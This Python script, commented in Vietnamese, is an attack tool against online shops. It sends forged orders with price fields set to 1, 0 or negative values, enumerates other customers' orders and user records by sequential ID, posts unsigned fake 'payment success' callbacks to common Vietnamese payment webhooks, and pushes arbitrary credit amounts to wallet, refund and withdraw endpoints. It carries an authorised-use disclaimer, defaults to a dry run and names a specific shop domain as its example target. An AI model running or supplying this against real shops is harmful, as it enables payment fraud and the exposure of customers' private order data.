#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
money_test.py - Kiểm thử logic-thanh-toán / ví / đơn hàng (business logic + IDOR + callback).
CHỈ dùng trên shop bạn sở hữu hoặc đã được uỷ quyền bằng văn bản.

Mặc định là DRY-RUN: chỉ in ra nó sẽ làm gì, không gửi request.
Thêm --yes để thật sự chạy.

Ví dụ:
  # 1) xem kế hoạch
  python3 money_test.py --base https://shop247vn.com
  # 2) chạy thật, có cookie đăng nhập
  python3 money_test.py --base https://shop247vn.com --yes \
      --cookie "PHPSESSID=xxx; laravel_session=yyy" --product 123 --qty 1
"""
import argparse
import json
import sys
import time
import urllib.parse

try:
    import requests
except ImportError:
    sys.exit("Thiếu requests. Cài: pip install requests")

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")

# Field giá/tổng hay bị tin ở client
PRICE_FIELDS = ["price", "unit_price", "amount", "total", "total_price", "subtotal",
                "grand_total", "pay_amount", "payment_amount", "final_price",
                "price_sale", "discount", "shipping_fee", "fee", "coin", "credit",
                "wallet", "balance", "quantity", "qty", "num", "quantity_buy"]

# Endpoint tạo đơn / giỏ / ví / khuyến mãi
CART_EPS = ["/api/cart/add", "/api/cart", "/api/cart/update", "/api/order/create",
            "/api/orders", "/api/order", "/api/checkout", "/api/buy",
            "/cart/add", "/cart/update", "/gio-hang/them", "/dat-hang",
            "/api/v1/cart", "/api/v1/order", "/api/v1/orders"]

WALLET_EPS = ["/api/wallet", "/api/wallet/add", "/api/wallet/topup", "/api/wallet/recharge",
              "/api/user/balance", "/api/user/wallet", "/api/balance/add",
              "/api/pay/create", "/api/payment/create", "/api/topup",
              "/api/credit/add", "/api/points/add", "/api/promo/apply",
              "/api/coupon/apply", "/api/voucher/apply", "/api/discount/apply",
              "/api/refund", "/api/withdraw", "/api/transfer"]

CALLBACK_EPS = ["/api/payment/ipn", "/api/payment/callback", "/api/payment/webhook",
                "/payment/ipn", "/payment/callback", "/ipn", "/callback",
                "/api/momo/ipn", "/api/vnpay/ipn", "/api/momo/callback",
                "/api/vnpay/callback", "/api/zalopay/callback", "/api/sepay/webhook",
                "/api/casso/webhook", "/webhook/payment", "/api/webhook"]


def s_new(cookie=None, token=None):
    s = requests.Session()
    s.headers.update({"User-Agent": UA, "Accept": "application/json, text/plain, */*"})
    if cookie:
        s.headers["Cookie"] = cookie
    if token:
        s.headers["Authorization"] = "Bearer " + token
    return s


def show(tag, r, note=""):
    if r is None:
        print("  [-] %-42s LỖI kết nối %s" % (tag, note))
        return
    body = (r.text or "")[:220].replace("\n", " ")
    print("  [%s] %-42s len=%-6d %s %s" % (r.status_code, tag, len(r.content or b""), note, body[:150]))


def probe_endpoints(s, base, eps, dry):
    print("\n=== Dò endpoint tồn tại ===")
    alive = []
    for p in eps:
        url = base.rstrip("/") + p
        if dry:
            print("  (dry) GET/POST", url)
            continue
        for m in ("GET", "POST"):
            try:
                r = s.request(m, url, json={}, timeout=10, allow_redirects=False)
            except Exception as e:
                print("  [-] %s %s %s" % (m, url, e))
                continue
            show(m + " " + p, r)
            if r.status_code not in (404, 405, 501):
                alive.append((m, url))
            time.sleep(0.2)
    return alive


def test_price_tamper(s, base, ep, product, qty, dry):
    """Gửi giá 1đ / số âm / số cực lớn và xem server có nhận không."""
    url = base.rstrip("/") + ep
    payloads = [
        ("giá = 1", {**{f: 1 for f in PRICE_FIELDS}, "product_id": product, "id": product, "quantity": qty}),
        ("giá = 0", {**{f: 0 for f in PRICE_FIELDS}, "product_id": product, "id": product, "quantity": qty}),
        ("giá âm", {**{f: -1000 for f in PRICE_FIELDS}, "product_id": product, "id": product, "quantity": qty}),
        ("qty âm", {"product_id": product, "id": product, "quantity": -5, "qty": -5, "price": 1}),
        ("qty cực lớn", {"product_id": product, "id": product, "quantity": 999999, "price": 1}),
        ("tràn số", {"product_id": product, "id": product, "quantity": 1, "price": 1e308}),
    ]
    print("\n=== Test sửa giá (%s) ===" % url)
    for name, body in payloads:
        if dry:
            print("  (dry) POST %s  %s  %s" % (url, name, json.dumps(body, ensure_ascii=False)[:120]))
            continue
        try:
            r = s.post(url, json=body, timeout=12, allow_redirects=False)
            show(name, r)
            if r.status_code in (200, 201) and any(k in (r.text or "").lower()
                                                  for k in ("success", "true", "ok", "order_id", "id\"")):
                print("      >>> ĐÁNG NGỜ: server nhận request. Kiểm tra đơn vừa tạo xem giá bao nhiêu.")
        except Exception as e:
            print("  [-] %s %s" % (name, e))
        time.sleep(0.3)


def test_idor(s, base, dry, cookie_b=None, start=1, end=15):
    """Đọc đơn/user của người khác bằng ID tuần tự."""
    print("\n=== Test IDOR (đọc chéo dữ liệu) ===")
    eps = ["/api/orders/%d", "/api/order/%d", "/api/orders/detail?id=%d",
           "/api/user/%d", "/api/users/%d", "/api/order/detail/%d",
           "/api/v1/orders/%d", "/order/%d"]
    for i in range(start, end + 1):
        for ep in eps:
            url = base.rstrip("/") + (ep % i)
            if dry:
                print("  (dry) GET", url)
                continue
            try:
                r = s.get(url, timeout=10, allow_redirects=False)
                if r.status_code == 200 and len(r.content or b"") > 40:
                    show("ID %d %s" % (i, ep), r, "<-- 200, soi kỹ JSON")
                time.sleep(0.12)
            except Exception:
                pass


def test_callback(s, base, dry):
    """Gọi lại webhook thanh toán, không chữ ký."""
    print("\n=== Test callback thanh toán (không chữ ký) ===")
    for ep in CALLBACK_EPS:
        url = base.rstrip("/") + ep
        bodies = [
            {"status": "success", "amount": 500000, "order_id": "1", "resultCode": 0},
            {"status": "PAID", "amount": 500000, "orderId": 1, "transaction_id": "TEST123"},
            {"resultCode": "0", "message": "Success", "orderCode": 1, "amount": 500000},
        ]
        for b in bodies:
            if dry:
                print("  (dry) POST %s %s" % (url, json.dumps(b, ensure_ascii=False)))
                continue
            try:
                r = s.post(url, json=b, timeout=10, allow_redirects=False)
                if r.status_code not in (404, 405):
                    show(ep, r, json.dumps(b, ensure_ascii=False)[:80])
                time.sleep(0.2)
            except Exception:
                pass


def test_wallet(s, base, dry):
    print("\n=== Test endpoint ví/credit nhận số tiền từ client ===")
    for ep in WALLET_EPS:
        url = base.rstrip("/") + ep
        for b in ({"amount": 999999, "credit": 999999},
                  {"amount": -999999},
                  {"amount": 1, "type": "deposit", "status": "success"}):
            if dry:
                print("  (dry) POST %s %s" % (url, json.dumps(b)))
                continue
            try:
                r = s.post(url, json=b, timeout=10, allow_redirects=False)
                if r.status_code not in (404, 405):
                    show(ep, r, json.dumps(b))
                time.sleep(0.2)
            except Exception:
                pass


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--cookie", default=None)
    ap.add_argument("--token", default=None)
    ap.add_argument("--product", default="1")
    ap.add_argument("--qty", default="1")
    ap.add_argument("--yes", action="store_true", help="chạy thật (mặc định chỉ in kế hoạch)")
    ap.add_argument("--only", default="all",
                    choices=["all", "ep", "price", "idor", "callback", "wallet"])
    a = ap.parse_args()
    base = a.base if a.base.startswith("http") else "https://" + a.base
    dry = not a.yes
    s = s_new(a.cookie, a.token)

    if dry:
        print("*** DRY-RUN: chưa gửi request nào. Thêm --yes để chạy thật ***\n")

    if a.only in ("all", "ep"):
        alive = probe_endpoints(s, base, CART_EPS + WALLET_EPS + CALLBACK_EPS, dry)
        if alive:
            print("\n  => Endpoint sống:")
            for m, u in alive:
                print("     ", m, u)
    if a.only in ("all", "price"):
        for ep in ["/api/cart/add", "/api/order/create", "/api/checkout"]:
            test_price_tamper(s, base, ep, a.product, a.qty, dry)
    if a.only in ("all", "idor"):
        test_idor(s, base, dry)
    if a.only in ("all", "callback"):
        test_callback(s, base, dry)
    if a.only in ("all", "wallet"):
        test_wallet(s, base, dry)

    print("\n[Xong] Đọc kỹ response: 200 + JSON có order_id/wallet mới = có vấn đề. "
          "Ghi lại request/response làm bằng chứng (Burp/curl -v).")


if __name__ == "__main__":
    main()
